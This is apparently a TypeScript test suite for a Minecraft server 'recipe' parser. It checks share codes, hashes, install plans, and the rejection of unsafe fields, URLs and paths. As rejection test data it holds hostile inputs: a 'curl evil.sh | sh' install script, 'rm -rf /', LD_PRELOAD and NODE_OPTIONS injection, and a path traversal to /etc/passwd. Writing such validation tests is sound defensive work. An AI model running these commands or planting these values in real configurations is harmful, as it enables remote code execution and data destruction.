import { expect, setDefaultTimeout, test } from 'bun:test';
setDefaultTimeout(30_000); // docs/testing.md: 5s default flakes under CPU load
import { createHash } from 'node:crypto';
import { readdirSync, readFileSync } from 'node:fs';
import { join } from 'node:path';
import {
  BASE_EGGS,
  BASE_EGG_VARIABLES,
  buildInstallPlan,
  decodeShareCode,
  encodeShareCode,
  exportRecipeJson,
  importRecipeJson,
  parseRecipe,
  recipeContentHash,
  validateRecipe,
  verifyArtifactBytes,
  type MicaRecipe,
} from './egg-recipe';

const sha = (text: string) => createHash('sha256').update(text).digest('hex');

function sampleRecipe(): MicaRecipe {
  return parseRecipe({
    schema: 'mica-recipe/1',
    name: 'SMP sinh tồn nhóm bạn',
    description: 'Paper + LuckPerms + Dynmap, cấu hình sẵn cho nhóm 10 người.',
    baseEggId: 'minecraft-paper',
    runtimeVersion: '26.3',
    tags: ['SMP', 'sinh tồn', 'plugin'],
    artifacts: [
      {
        kind: 'plugin', name: 'LuckPerms',
        source: { type: 'modrinth', projectId: 'luckperms', versionId: 'AbC123xY' },
        fileName: 'LuckPerms-Bukkit-5.4.141.jar', sha256: sha('luckperms-jar'),
      },
      {
        kind: 'plugin', name: 'Dynmap',
        source: { type: 'modrinth', projectId: 'dynmap', versionId: 'XyZ789aB' },
        fileName: 'Dynmap-3.7.jar', sha256: sha('dynmap-jar'),
      },
      {
        kind: 'datapack', name: 'Terralith',
        source: { type: 'url', url: 'https://cdn.example.com/terralith.zip' },
        fileName: 'terralith.zip', sha256: sha('terralith-zip'),
      },
    ],
    configOverrides: { 'server.properties': { motd: 'Server nhóm mình', 'max-players': '20' } },
    variables: { MINECRAFT_VERSION: '26.3' },
  });
}

test('base egg allowlist matches eggs/*.mica.json in repo', () => {
  const dir = join(import.meta.dir, '..', 'eggs');
  const ids = readdirSync(dir)
    .filter((file) => file.endsWith('.mica.json'))
    .map((file) => (JSON.parse(readFileSync(join(dir, file), 'utf8')) as { id: string }).id)
    .sort();
  expect(BASE_EGGS.map((egg) => egg.id as string).sort()).toEqual(ids);
});

test('share code round-trips and is compact', () => {
  const recipe = sampleRecipe();
  const code = encodeShareCode(recipe);
  expect(code.startsWith('MICA1.')).toBe(true);
  expect(code.length).toBeLessThan(1500);
  expect(decodeShareCode(code)).toEqual(recipe);
  // Dán mã có khoảng trắng/xuống dòng vẫn đọc được.
  expect(decodeShareCode(`  ${code.slice(0, 20)}\n${code.slice(20)} `)).toEqual(recipe);
});

test('JSON export/import round-trips; content hash is stable', () => {
  const recipe = sampleRecipe();
  const json = exportRecipeJson(recipe);
  expect(importRecipeJson(json)).toEqual(recipe);
  expect(recipeContentHash(importRecipeJson(json))).toBe(recipeContentHash(recipe));
  expect(() => importRecipeJson('không phải json')).toThrow('invalid recipe');
});

test('tampered share code is rejected by checksum', () => {
  const code = encodeShareCode(sampleRecipe());
  const [prefix, payload, checksum] = code.split('.');
  const flipped = payload.slice(0, -2) + (payload.endsWith('A') ? 'B' : 'A') + payload.slice(-1);
  expect(() => decodeShareCode(`${prefix}.${flipped}.${checksum}`)).toThrow();
  expect(() => decodeShareCode(`${prefix}.${payload}.00000000`)).toThrow('checksum');
  expect(() => decodeShareCode('MICA1.không-hợp-lệ')).toThrow('invalid share code');
  expect(() => decodeShareCode('hello')).toThrow('invalid share code');
});

test('recipes can never carry scripts, startup or images', () => {
  const base = sampleRecipe() as unknown as Record<string, unknown>;
  for (const evil of [
    { ...base, installScript: 'curl evil.sh | sh' },
    { ...base, startup: 'java -jar evil.jar' },
    { ...base, dockerImages: { x: 'evil/image' } },
    { ...base, artifacts: [{ ...(base.artifacts as object[])[0], script: 'rm -rf /' }] },
    { ...base, configOverrides: { 'x.yml': { nested: { command: 'op me' } } } },
  ]) {
    expect(() => parseRecipe(evil)).toThrow('forbidden field');
  }
});

test('validation rejects unknown base egg, bad hash, unsafe URL and paths', () => {
  const base = sampleRecipe() as unknown as Record<string, any>;
  expect(() => parseRecipe({ ...base, baseEggId: 'egg-tu-che' })).toThrow('unknown base egg');
  const badHash = structuredClone(base);
  badHash.artifacts[0].sha256 = 'xyz';
  expect(() => parseRecipe(badHash)).toThrow('sha256');
  for (const url of [
    'http://cdn.example.com/a.jar',
    'https://127.0.0.1/a.jar',
    'https://192.168.1.10/a.jar',
    'https://localhost/a.jar',
    'https://user:pass@cdn.example.com/a.jar',
  ]) {
    const evil = structuredClone(base);
    evil.artifacts[2].source.url = url;
    expect(() => parseRecipe(evil)).toThrow('url');
  }
  const traversal = structuredClone(base);
  traversal.artifacts[0].fileName = '../evil.jar';
  expect(() => parseRecipe(traversal)).toThrow('fileName');
  const badConfig = structuredClone(base);
  badConfig.configOverrides = { '../../etc/passwd.txt': { x: 'y' } };
  expect(() => parseRecipe(badConfig)).toThrow('config path');
  const dup = structuredClone(base);
  dup.artifacts[1].fileName = dup.artifacts[0].fileName;
  expect(() => parseRecipe(dup)).toThrow('duplicate');
});

test('tags are normalized (Vietnamese diacritics stripped)', () => {
  expect(sampleRecipe().tags).toEqual(['smp', 'sinh-ton', 'plugin']);
});

test('hash verification accepts exact bytes and rejects mismatch', () => {
  const recipe = sampleRecipe();
  const artifact = recipe.artifacts[0];
  expect(verifyArtifactBytes(artifact, new TextEncoder().encode('luckperms-jar'))).toBe(true);
  expect(verifyArtifactBytes(artifact, new TextEncoder().encode('luckperms-jar-bi-doi'))).toBe(false);
  expect(verifyArtifactBytes(artifact, new Uint8Array(0))).toBe(false);
});

test('install plan only runs the allowlisted base egg script', () => {
  const plan = buildInstallPlan(sampleRecipe());
  expect(plan[0].type).toBe('base-egg-install');
  expect(plan.filter((step) => step.type === 'base-egg-install')).toHaveLength(1);
  const downloads = plan.filter((step) => step.type === 'download-artifact');
  expect(downloads.map((step) => step.targetPath)).toEqual([
    'plugins/LuckPerms-Bukkit-5.4.141.jar',
    'plugins/Dynmap-3.7.jar',
    'world/datapacks/terralith.zip',
  ]);
  expect(plan.some((step) => step.type === 'write-config')).toBe(true);
  expect(plan.some((step) => step.type === 'set-variable')).toBe(true);
});


test('M5/L6: variables/config/kind subset checks and deep-nesting guard', () => {
  const base = sampleRecipe();
  for (const variables of [
    { LD_PRELOAD: '/tmp/x.so' }, { NODE_OPTIONS: '--require /tmp/x' },
    { MAIN_FILE: 'evil.js' }, { CRON_COMMAND: 'curl evil' },
    { SERVER_JARFILE: 'evil.jar' }, { DISCORD_TOKEN: 'x' },
    { SERVER_SOFTWARE: 'spigot' }, { UNKNOWN_VAR: 'x' },
  ]) {
    expect(() => parseRecipe({ ...base, variables })).toThrow('invalid recipe: variable');
  }
  // Bughunt48: runtimeVersion pins MINECRAFT_VERSION into variables.
  expect(parseRecipe({ ...base, variables: { SERVER_SOFTWARE: 'purpur' } }).variables)
    .toEqual({ SERVER_SOFTWARE: 'purpur', MINECRAFT_VERSION: '26.3' });
  for (const configOverrides of [
    { 'ops.json': { x: 'y' } },
    { 'plugins/Evil/config.yml': { 'rcon.password': 'x' } },
    { 'server.properties': { 'online-mode': 'false' } },
    { 'server.properties': { 'server-port': '25566' } },
    { 'random.txt': { x: 'y' } },
  ]) {
    expect(() => parseRecipe({ ...base, configOverrides })).toThrow('invalid recipe');
  }
  // Plugin artifact on Bedrock (no plugin feature) rejected.
  expect(() => parseRecipe({ ...base, baseEggId: 'minecraft-bedrock', variables: {}, configOverrides: {} }))
    .toThrow('not supported');
  // Non-443 artifact URL rejected at parse time.
  const badUrl = structuredClone(base);
  badUrl.artifacts[2].source.url = 'https://cdn.example.com:8443/terralith.zip';
  expect(() => parseRecipe(badUrl)).toThrow('url');
  // Deep nesting: clean error, no stack overflow.
  let deep: Record<string, unknown> = { x: 1 };
  for (let i = 0; i < 200; i += 1) deep = { nested: deep };
  expect(() => parseRecipe({ ...base, extra: deep })).toThrow('too deeply nested');
  // Metadata sync: every allowed variable exists on its egg file.
  const dir = join(import.meta.dir, '..', 'eggs');
  for (const file of readdirSync(dir).filter((f) => f.endsWith('.mica.json'))) {
    const egg = JSON.parse(readFileSync(join(dir, file), 'utf8')) as {
      id: string; variables: Array<{ envVariable: string }>;
    };
    const eggVars = new Set(egg.variables.map((v) => v.envVariable));
    for (const key of Object.keys(BASE_EGG_VARIABLES[egg.id] ?? {})) {
      expect(eggVars.has(key)).toBe(true);
    }
  }
});

test('hangar artifacts: creation rejected, legacy read/plan allowed, share/export refused (L3)', () => {
  const legacyRaw = {
    schema: 'mica-recipe/1', name: 'SMP Hangar cũ', description: '',
    baseEggId: 'minecraft-paper', tags: ['smp'],
    artifacts: [{
      kind: 'plugin', name: 'ViaVersion',
      source: { type: 'hangar', projectId: 'ViaVersion', versionId: '5.9.0' },
      fileName: 'ViaVersion-5.9.0.jar', sha256: sha('viaversion-jar'),
    }],
    configOverrides: {}, variables: {},
  };
  expect(() => parseRecipe(legacyRaw)).toThrow('hangar source retired');
  const legacy = parseRecipe(legacyRaw, { allowLegacyHangar: true });
  expect(legacy.artifacts[0].source.type).toBe('hangar');
  /* Already-published legacy recipe stays hashable/plannable and
     installs in place; validateRecipe knows the legacy context. */
  expect(recipeContentHash(legacy)).toHaveLength(64);
  expect(buildInstallPlan(legacy).some((step) => step.type === 'download-artifact'))
    .toBe(true);
  expect(validateRecipe(legacy, { allowLegacyHangar: true })).toEqual([]);
  expect(validateRecipe(legacy)).not.toEqual([]);
  /* Bughunt10 L3: export/share must not emit artifacts import
     would reject — they refuse up front with the same stable error. */
  expect(() => exportRecipeJson(legacy)).toThrow('hangar source retired');
  expect(() => encodeShareCode(legacy)).toThrow('hangar source retired');
});

test('L4: new recipes cannot pin Hangar via URL source; legacy URL pins still read', () => {
  const base = {
    schema: 'mica-recipe/1', name: 'SMP URL Hangar', description: '',
    baseEggId: 'minecraft-paper', tags: [],
    configOverrides: {}, variables: {},
  };
  for (const url of [
    'https://hangarcdn.papermc.io/plugins/ViaVersion/versions/5.9.0/PAPER/ViaVersion.jar',
    'https://hangar.papermc.io/api/v1/projects/ViaVersion/versions/5.9.0/PAPER/download',
  ]) {
    const raw = { ...base, artifacts: [{
      kind: 'plugin', name: 'ViaVersion',
      source: { type: 'url', url },
      fileName: 'ViaVersion.jar', sha256: sha('viaversion-jar'),
    }] };
    expect(() => parseRecipe(raw)).toThrow('hangar source retired');
    const legacy = parseRecipe(raw, { allowLegacyHangar: true });
    expect(legacy.artifacts[0].source.type).toBe('url');
    expect(() => exportRecipeJson(legacy)).toThrow('hangar source retired');
  }
  /* Non-Hangar public HTTPS URL pins stay allowed. */
  const ok = parseRecipe({ ...base, artifacts: [{
    kind: 'plugin', name: 'ViaVersion',
    source: { type: 'url', url: 'https://cdn.example.com/ViaVersion.jar' },
    fileName: 'ViaVersion.jar', sha256: sha('viaversion-jar'),
  }] });
  expect(ok.artifacts[0].source.type).toBe('url');
});
